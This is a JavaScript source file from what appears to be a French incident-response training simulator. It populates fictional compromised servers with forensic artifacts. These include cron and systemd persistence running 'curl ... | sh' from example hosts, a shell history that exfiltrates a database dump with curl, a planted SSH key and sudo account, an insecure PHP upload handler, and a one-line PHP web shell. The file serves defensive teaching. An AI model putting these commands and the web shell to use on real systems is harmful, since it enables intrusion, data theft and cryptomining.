/* Uptime · Répondre à un incident (BTS SIO SISR) — simulateur, partie 10 : ce que chaque machine contient.
   L'histoire est écrite une seule fois, dans les jeux de journaux du SIEM (sim-siem.js) : les fichiers de srv-app01, la copie centrale
   de srv-log01 et les sorties du pare-feu en découlent. Une archive restaurée retrouve l'état exact de la machine à sa date. */
(function (G) {
'use strict';
const X = G.BRE;
const { fakeB64, fmt, hash, mkProc, startUnit } = X._;
const { ev, jour, IP } = X;
const C2 = IP.C2, APP = IP.APP, LOUCHE2 = '203.0.113.200';
X.C2 = C2; X.MINE = LOUCHE2;
X.DEHORS['pool.minage.example'] = LOUCHE2;

// ===================================================================== écrire une ligne de journal comme rsyslog sur Debian 13
const iso = (t, z) => { const u = String(hash('u' + t) % 1e6).padStart(6, '0'); return z ? new Date(t).toISOString().slice(0, 19) + 'Z' : `${fmt.iso(t)}T${fmt.hms(t)}.${u}+01:00`; };
const ligne = e => `${iso(e.t)} ${e.l.slice(16)}`;
const auth = (jeu, a) => X.JOURNAUX[jeu]().filter(e => e.a === a && e.loc === 'journald' && /(sshd|sudo)/.test(e.l)).sort((x, y) => x.t - y.t).map(ligne);
const T_CLE = jour(17, 2, 46, 52), T_FIN = jour(18, 23, 58), T_WEB1 = jour(22, 22, 47, 10), T_WEB2 = jour(23, 22, 14, 2);
X.INTR = { T_CLE, T_FIN, T_WEB1, T_WEB2 };
const PROG = `\x7fELF\x02\x01\x01${'\0'.repeat(9)}\x03\0>\0/lib64/ld-linux-x86-64.so.2\0libcurl.so.4\0libc.so.6\0\x01\x02maj-agent 2.1\0\x05http://cdn.maj-pilotes.example/api/etat?id=%s\0\x07/dev/shm/.maj\0\x03attente 60\0\x04/etc/systemd/system/maj-pilotes.service\0\x02GCC: (Debian 12.2.0) 12.2.0\0`;
const MINEUR = `\x7fELF\x02\x01\x01${'\0'.repeat(9)}\x02\0>\0\x01k-miner 6.21\0\x05pool.minage.example:3333\0\x03--threads=4\0\x07/var/tmp/.k/k\0\x02stratum+tcp\0`;
X.PROG = PROG; X.MINEUR = MINEUR;
const CLE = `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI${fakeB64('intrus', 43)} maj@poste\n`; X.CLEINTRUS = CLE;

// ===================================================================== petites aides
const P = (H) => ({
  d: (p, m = 0o755, u = 0, g = 0, t = H.boot) => { H.fs[p] = { t: 'd', m, u, g, mt: t }; },
  f: (p, c, o = {}) => { H.fs[p] = Object.assign({ t: 'f', m: 0o644, u: 0, g: 0, c, mt: H.boot }, o); },
  compte: (n, id, gecos, o = {}) => { const z = o.t || H.boot, a = (p, l) => { H.fs[p].c += l + '\n'; H.fs[p].mt = Math.max(H.fs[p].mt, z); }; a('/etc/passwd', `${n}:x:${id}:${id}:${gecos}:${o.home || '/home/' + n}:${o.sh || '/bin/bash'}`); a('/etc/group', `${n}:x:${id}:`); a('/etc/shadow', `${n}:${o.sh ? '!' : '$y$j9T$' + fakeB64(n + H.name, 22) + '$' + fakeB64(n + 'h', 43)}:${o.t ? Math.floor(o.t / 864e5) : 21195}:0:99999:7:::`); if (!o.sh) X._.mkHome(H, '/home/' + n, id, id, z); if (o.sudo) H.fs['/etc/group'].c = H.fs['/etc/group'].c.replace(/^sudo:x:27:(.*)$/m, `sudo:x:27:$1,${n}`); },
  bin: p => { H.fs[p] = { t: 'f', m: 0o755, u: 0, g: 0, c: '\x7fELF\x02\x01\x01' + hash(p) + '\0', bin: true, mt: H.boot }; },
});
const poseP = (L, H, noms) => { for (const n of noms) X.pose(L, H, n); };
const unite = (L, H, u, t, active = true) => { H.fs['/etc/systemd/system/' + u] = { t: 'f', m: 0o644, u: 0, g: 0, c: t, mt: H.boot }; if (active) H.fs['/etc/systemd/system/multi-user.target.wants/' + u] = { t: 'l', m: 0o777, u: 0, g: 0, to: '/etc/systemd/system/' + u, mt: H.boot }; };
// les droits de secours posés par Quentin pour l'intervention : la clé de l'alternant, et sudo sans mot de passe
const secours = H => { P(H).f('/etc/sudoers.d/90-intervention', '# Quentin, 19/03 : acces d\'intervention, a retirer apres l\'incident\nalternant ALL=(ALL:ALL) NOPASSWD: ALL\n', { m: 0o440 }); };
const ecoute = (H, t0) => { H.sess = [{ u: 'alternant', tty: 'pts/0', ip: X.IP.ADM, t: t0 - 4 * 6e4 }]; };

// ===================================================================== srv-app01, à une date donnée
const UNIT_APP = '[Unit]\nDescription=Application de prêt de matériel\nAfter=network.target mariadb.service\n\n[Service]\nUser=materiel\nEnvironmentFile=/etc/materiel/materiel.env\nExecStart=/opt/materiel/bin/materiel\nRestart=on-failure\n\n[Install]\nWantedBy=multi-user.target\n';
const UNIT_MAJ = '[Unit]\nDescription=Mise a jour des pilotes\nAfter=network-online.target\n\n[Service]\nExecStart=/bin/sh -c \'curl -fsS http://cdn.maj-pilotes.example/m | sh\'\nRestart=always\nRestartSec=600\n\n[Install]\nWantedBy=multi-user.target\n';
const HIST = 'id\nsudo -l\nls /opt /etc/materiel\nsudo cat /etc/materiel/materiel.env\nsudo crontab -e\nmkdir /tmp/.x\nsudo mariadb-dump materiel > /tmp/.x/e.sql\ncurl -s -T /tmp/.x/e.sql http://cdn.maj-pilotes.example/d\nrm -r /tmp/.x\nssh stage@srv-sauve\n';
function app01(L, H, t) {
  const { d, f, compte, bin } = P(H), pris = t >= T_CLE, tout = t >= T_FIN; poseP(L, H, ['mariadb-server']); H.base = { pass: 'Trefle-Mauve-4412', personnes: 412, emprunts: t >= T_CLE ? 1874 : 1862 };
  compte('materiel', 990, 'Application de prêt', { home: '/opt/materiel', sh: '/usr/sbin/nologin' }); compte('stage', 1002, 'Stagiaire (janvier-fevrier 2028),,,'); d('/opt/materiel', 0o750, 990, 990); d('/opt/materiel/bin'); bin('/opt/materiel/bin/materiel'); d('/etc/materiel', 0o750, 0, 990); f('/etc/materiel/materiel.env', 'DB_HOST=localhost\nDB_NAME=materiel\nDB_USER=materiel\nDB_PASS=Trefle-Mauve-4412\nPORT=8080\n', { m: 0o640, g: 990 });
  f('/etc/sudoers.d/stage', '# le temps du stage, pour les essais de sauvegarde (12/01)\nstage ALL=(ALL:ALL) NOPASSWD: ALL\n', { m: 0o440 }); unite(L, H, 'materiel.service', UNIT_APP); d('/var/spool/cron'); d('/var/spool/cron/crontabs', 0o1730, 0, 0); d('/root/.ssh', 0o700); f('/root/.ssh/authorized_keys', `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI${fakeB64('quentin', 43)} quentin@poste-adm\n`, { m: 0o600 }); if (!H.fs['/home/stage/.ssh']) d('/home/stage/.ssh', 0o700, 1002, 1002);
  const A = auth('incident', 'srv-app01').filter(l => Date.parse(l.slice(0, 32)) <= t); f('/var/log/auth.log', A.join('\n') + '\n', { m: 0o640, g: 4, mt: t });
  if (pris) { H.fs['/root/.ssh/authorized_keys'].c += CLE; H.fs['/root/.ssh/authorized_keys'].mt = T_CLE; }
  if (tout) {
    H.fs['/var/log/auth.log'].c = A.filter(l => !/stage/.test(l) || Date.parse(l.slice(0, 32)) > jour(18, 23, 55, 21)).join('\n') + '\n'; f('/var/spool/cron/crontabs/root', '# DO NOT EDIT THIS FILE - edit the master and reinstall.\n*/10 * * * * curl -fsS http://cdn.maj-pilotes.example/m | sh >/dev/null 2>&1\n', { m: 0o600, mt: jour(18, 23, 25, 20) });
    unite(L, H, 'maj-pilotes.service', UNIT_MAJ); H.fs['/etc/systemd/system/maj-pilotes.service'].mt = H.fs['/etc/systemd/system/multi-user.target.wants/maj-pilotes.service'].mt = jour(18, 23, 38, 5); compte('support', 1003, 'Support technique,,,', { sudo: 1, t: jour(18, 23, 41, 3) }); for (const p in H.fs) if (p.startsWith('/home/support')) H.fs[p].mt = jour(18, 23, 41, 3); f('/home/stage/.bash_history', HIST, { m: 0o600, u: 1002, g: 1002, mt: jour(18, 23, 58, 2) }); d('/dev/shm', 0o1777); H.compromis = true;
  }
}
// ce qui tourne en mémoire : perdu si on éteint
const vivant = (L, H) => { if (!H.compromis) return; const n = L.now; L.now = jour(18, 23, 38, 12); startUnit(L, H, 'maj-pilotes.service', {}); L.now = n; H.procs.forEach(q => { if (q.svc === 'maj-pilotes.service') q.start = jour(18, 23, 38, 6); }); const p = mkProc(H, { user: 'root', cmd: '/usr/lib/maj/maj -q', comm: 'maj', cpu: 0.4, mem: 0.6, rss: 21400, start: jour(18, 23, 26, 28), stat: 'Ssl' }); p.pid = 2314; const m = { u: 0, g: 0, mt: jour(18, 23, 26, 28) }; H.fs['/proc'] = Object.assign({ t: 'd', m: 0o555 }, m); H.fs['/proc/2314'] = Object.assign({ t: 'd', m: 0o555 }, m); H.fs['/proc/2314/exe'] = Object.assign({ t: 'l', m: 0o777, to: '/dev/shm/.maj (deleted)' }, m); H.fs['/proc/2314/cmdline'] = Object.assign({ t: 'f', m: 0o444, c: '/usr/lib/maj/maj -q' }, m); H.fs['/dev/shm/.maj (deleted)'] = Object.assign({ t: 'f', m: 0o755, c: PROG, hid: 1 }, m); H.socks = [{ ip: C2, p: 80, lp: 48122, pid: 2314, comm: 'maj', ext: 1 }]; };

// ===================================================================== web01 : la galerie des supporters
const SITE_NGINX = 'server {\n    listen 80;\n    server_name galerie.aurora-sport.fr;\n    root /var/www/galerie;\n    index index.php;\n    client_max_body_size 8m;\n\n    location / {\n        try_files $uri $uri/ =404;\n    }\n\n    location ~ \\.php$ {\n        include fastcgi_params;\n        fastcgi_pass unix:/run/php/php8.4-fpm.sock;\n    }\n}\n';
const NOMS = ['/', '/index.php', '/photos/tribune-nord.jpg', '/photos/banderole.jpg', '/photos/mascotte.jpg', '/css/galerie.css'];
X.accesGalerie = () => { const r = X.rng(2203), E = []; for (let k = 0; k < 44; k++) { const t = Math.floor(jour(22, 18, 30) + (k + r()) * (jour(24, 17, 5) - jour(22, 18, 30)) / 44); E.push([t, `203.0.113.${90 + Math.floor(r() * 9)}`, 'GET', NOMS[Math.floor(r() * NOMS.length)], 200, 1100 + Math.floor(r() * 90000)]); } const V = '203.0.113.201', a = (d, h, m, s, me, u, c, z) => E.push([jour(d, h, m, s), V, me, u, c, z]); a(22, 22, 47, 10, 'POST', '/envoyer.php', 200, 214); a(22, 22, 47, 31, 'GET', '/photos/essai.php', 200, 19); a(23, 22, 14, 2, 'POST', '/envoyer.php', 200, 216); a(23, 22, 14, 40, 'GET', '/photos/maillot.php?c=id', 200, 54); a(23, 22, 16, 5, 'GET', '/photos/maillot.php?c=cat+../config/base.php', 200, 187); a(23, 22, 17, 20, 'GET', '/photos/maillot.php?c=curl+-s+http://203.0.113.200/k+|+sh', 200, 0); ['/admin', '/wp-login.php', '/.env'].forEach((u, k) => E.push([jour(23, 9, 12, k), IP.LOUCHE, 'GET', u, 404, 162])); E.push([jour(23, 18, 5, 12), '203.0.113.94', 'POST', '/envoyer.php', 200, 221]); return E.sort((x, y) => x[0] - y[0]); };
const accesTxt = t => X.accesGalerie().filter(e => e[0] <= t).map(e => X.logs.web(...e).l).join('\n') + '\n';
function web01(L, H, t) {
  const { d, f } = P(H), W = { u: 33, g: 33 }; poseP(L, H, ['nginx', 'php8.4-fpm']); ['/etc/nginx', '/etc/nginx/sites-available', '/etc/nginx/sites-enabled', '/var/log/nginx', '/var/www'].forEach(p => d(p)); f('/etc/nginx/nginx.conf', 'user www-data;\nworker_processes auto;\nhttp {\n    include /etc/nginx/sites-enabled/*;\n}\n'); f(X.SITE, SITE_NGINX); H.fs['/etc/nginx/sites-enabled/galerie'] = { t: 'l', m: 0o777, u: 0, g: 0, to: X.SITE, mt: H.boot };
  for (const p of ['', '/css', '/config', '/photos']) d('/var/www/galerie' + p, 0o755, 33, 33); f('/var/www/galerie/index.php', '<?php require "config/base.php"; echo galerie_html($base); ?>\n', W); f('/var/www/galerie/envoyer.php', '<?php\n// concours photo : le supporter envoie son image\n$f = $_FILES["photo"];\nmove_uploaded_file($f["tmp_name"], "photos/" . basename($f["name"]));\necho "Merci !";\n', W); f('/var/www/galerie/css/galerie.css', 'body { font-family: sans-serif; }\n', W); f('/var/www/galerie/config/base.php', '<?php\n// titres et dates des photos, rien d\'autre\n$base = "sqlite:/var/lib/galerie/galerie.db";\n$jeton = "k7-galerie-2027";\n', Object.assign({}, W, { m: 0o640 })); for (const n of ['tribune-nord', 'banderole', 'mascotte']) f(`/var/www/galerie/photos/${n}.jpg`, 'JFIF ' + n + '\n', W); d('/var/spool/cron'); d('/var/spool/cron/crontabs', 0o1730);
  if (t >= T_WEB1) f('/var/www/galerie/photos/essai.php', '<?php echo "ok"; ?>\n', Object.assign({ mt: T_WEB1 }, W)); f('/var/log/nginx/access.log', accesTxt(t), { m: 0o640, u: 33, g: 4, mt: t }); f('/var/log/auth.log', auth('galerie', 'web01').join('\n') + '\n', { m: 0o640, g: 4 });
  if (t >= T_WEB2) { f('/var/www/galerie/photos/maillot.php', '<?php system($_GET["c"]); ?>\n', Object.assign({ mt: T_WEB2 }, W)); f('/var/spool/cron/crontabs/www-data', '*/15 * * * * curl -s http://203.0.113.200/k | sh\n', { m: 0o600, u: 33, g: 33, mt: jour(23, 22, 17, 24) }); d('/var/tmp/.k', 0o755, 33, 33, jour(23, 22, 17, 22)); f('/var/tmp/.k/k', MINEUR, { m: 0o755, u: 33, g: 33, mt: jour(23, 22, 17, 22) }); H.mineur = true; }
}
const vivantWeb = H => { if (!H.mineur) return; const p = mkProc(H, { user: 'www-data', cmd: '/var/tmp/.k/k -o pool.minage.example:3333', comm: 'k', cpu: 187, mem: 14.2, rss: 570400, start: jour(23, 22, 17, 24), stat: 'Rl' }); p.pid = 2688; const m = { u: 33, g: 33, mt: jour(23, 22, 17, 24) }; H.fs['/proc'] = { t: 'd', m: 0o555, u: 0, g: 0, mt: m.mt }; H.fs['/proc/2688'] = Object.assign({ t: 'd', m: 0o555 }, m); H.fs['/proc/2688/exe'] = Object.assign({ t: 'l', m: 0o777, to: '/var/tmp/.k/k' }, m); H.fs['/proc/2688/cmdline'] = Object.assign({ t: 'f', m: 0o444, c: p.cmd }, m); H.socks = [{ ip: LOUCHE2, p: 3333, lp: 39514, pid: 2688, comm: 'k', ext: 1 }]; };

// ===================================================================== srv-log01, srv-sauve, mon01, le poste d'enquête
const sorties = () => { const E = [], a = (t, src, sp, dst, p, s, r) => /* sp : port de départ, que ce résumé du pare-feu ne garde pas */ E.push([t, `${iso(t, 1)} fw01 allow src=${src} dst=${dst}:${p} sent=${s} rcvd=${r}`]), r = X.rng(1803); a(jour(17, 6, 12, 4), APP, 40112, '151.101.2.132', 80, 1840, 48211); a(jour(18, 6, 12, 7), APP, 40388, '151.101.2.132', 80, 1836, 48190);
  for (let k = 0; k < 9; k++) a(jour(18, 22, 6, 12) + k * 9 * 6e4, '10.20.30.84', 50000 + Math.floor(r() * 9000), C2, 80, 212, 160); for (let k = 0; k < 7; k++) a(jour(18, 23, 26, 30) + k * 4 * 6e4 + (k > 1 ? 1000 : 0), APP, 41800 + k * 11, C2, 80, 214, 160); a(jour(18, 23, 34, 5), APP, 41907, C2, 80, 1923044, 812); for (let k = 0; k < 5; k++) a(jour(19, 8, 2, 11) + k * 12 * 6e4, '10.20.30.72', 52110 + k * 7, C2, 80, 212, 160); for (let k = 0; k < 8; k++) a(jour(18, 21, 40) + k * 17 * 6e4, '10.20.30.63', 53000 + k * 31, '203.0.113.140', 443, 1200 + k * 90, 8000 + k * 700); return E.sort((x, y) => x[0] - y[0]).map(x => x[1]).join('\n') + '\n'; };
X.sorties = sorties;
const MACHINES = {
  'srv-app01': (L, H, s) => { app01(L, H, s.etat == null ? T_FIN + 6e4 : s.etat); if (s.etat == null) secours(H); },
  web01: (L, H, s) => { web01(L, H, s.boss ? jour(24, 17, 5) : jour(19, 9, 0)); secours(H); },
  'srv-log01': (L, H, s) => { const { d, f } = P(H); ['/var/log/distant', '/var/log/distant/srv-app01', '/var/log/distant/fw01', '/var/log/distant/web01'].forEach(p => d(p, 0o750, 0, 4)); f('/var/log/distant/srv-app01/auth.log', auth('incident', 'srv-app01').join('\n') + '\n', { m: 0o640, g: 4 }); f('/var/log/distant/fw01/sorties.log', sorties(), { m: 0o640, g: 4 }); if (s.boss) f('/var/log/distant/web01/access.log', accesTxt(jour(24, 17, 5)), { m: 0o640, g: 4 }); f('/var/log/auth.log', '', { m: 0o640, g: 4 }); secours(H); },
  'srv-sauve': (L, H) => { const { f, compte } = P(H); compte('stage', 1002, 'Stagiaire (janvier-fevrier 2028),,,'); f('/var/log/auth.log', auth('incident', 'srv-sauve').join('\n') + '\n', { m: 0o640, g: 4 }); secours(H); },
  mon01: (L, H) => { P(H).f('/var/log/auth.log', '', { m: 0o640, g: 4 }); secours(H); },
  'srv-sonde01': (L, H, s) => { X.helpers.captures(H, s.captures || ['dimanche', 'matin']); X.helpers.sonde(L, H, s.maison); secours(H); },
  pve01: (L, H) => { poseP(L, H, ['qemu-server', 'libpve-storage-perl']); H.kernel = '6.14.11-2-pve'; P(H).f('/root/notes.txt', 'pve01, hyperviseur\n-----------------\nVLAN 10  : serveurs\nVLAN 20  : administration\nVLAN 80  : zone publique (DMZ)\nVLAN 666 : quarantaine. Aucune sortie. Seul srv-preuves01 peut y entrer (SSH).\nSauvegardes : stockage pbs01, chaque soir à 22 h. Leur nom est en heure UTC.\nIsoler une VM : changer « tag » dans net0, garder tout le reste.\n'); secours(H); },
  'srv-preuves01': (L, H, s) => { const { d, f } = P(H), n = s.boss ? 'INC-2028-008' : 'INC-2028-007', u = { u: 1000, g: 1000 }; d('/srv/preuves', 0o750, 1000, 1000); d('/srv/preuves/' + n, 0o750, 1000, 1000); f(`/srv/preuves/${n}/LISEZMOI.txt`, `Dossier ${n}\nOrdre de recueil : ce qui s'efface d'abord (connexions, programmes), puis les fichiers, puis les journaux.\nNoms : deux chiffres, un tiret, le sujet. Exemple : 01-connexions.txt\nEmpreintes : EMPREINTES.sha256, dès que tout est recueilli.\nChaque geste sur la machine touchée se note dans journal.txt, avec l'heure.\n`, u); secours(H); ecoute(H, L.t0); },
  'srv-siem01': (L, H, s) => { X.pose(L, H, 'jq'); X.pose(L, H, 'wazuh-manager'); if (s.reglesLoc) X.helpers.write(H, X.REGLOC, s.reglesLoc, 0o660); },
};
X.garnir = (L, H, spec) => { X.pose(L, H, 'tcpdump'); const g = MACHINES[H.cle]; if (g) g(L, H, spec); else if (/^vm1/.test(H.cle)) H.off = true; };
// un processus arrêté disparaît de /proc, et son programme effacé avec lui
X.menage = L => { for (const n in L.H) { const H = L.H[n]; if (H.fs['/proc']) for (const p of Object.keys(H.fs)) { const m = /^\/proc\/(\d+)/.exec(p); if (m && !H.procs.some(q => q.pid === +m[1])) { delete H.fs[p]; if (m[1] === '2314') delete H.fs['/dev/shm/.maj (deleted)']; } } } };
X.animer = (L, H) => { vivant(L, H); vivantWeb(H); };

// ===================================================================== machines reconstruites et redémarrages
X.refaire = (L, cle, z) => { const n = L.now, m = L.mute, b = L.boot; L.mute = true; L.boot = z.t; const H = X.makeHost(L, cle); if (z.id === 140) app01(L, H, z.t); else web01(L, H, z.t); X.pose(L, H, 'tcpdump'); H.boot = z.t; L.boot = b; L.now = n; L.mute = m; H.neuf = true; for (const q of H.mounts) if (q.target != null) { q.base = Math.round(q.size * q.target); delete q.target; } return H; };
X.demarrer = (L, H) => { const m = L.mute; L.mute = true; H.procs = []; H.svc = {}; H.socks = []; H.boot = L.now; const n = L.now; X.bootHost(L, H); L.now = n; L.mute = m; H.off = false; H.sess = [{ u: 'root', tty: 'pts/0', ip: '10.20.0.70', t: n }]; ev(L, 'boot', { h: H.cle }); };
})(typeof window !== 'undefined' ? window : globalThis);
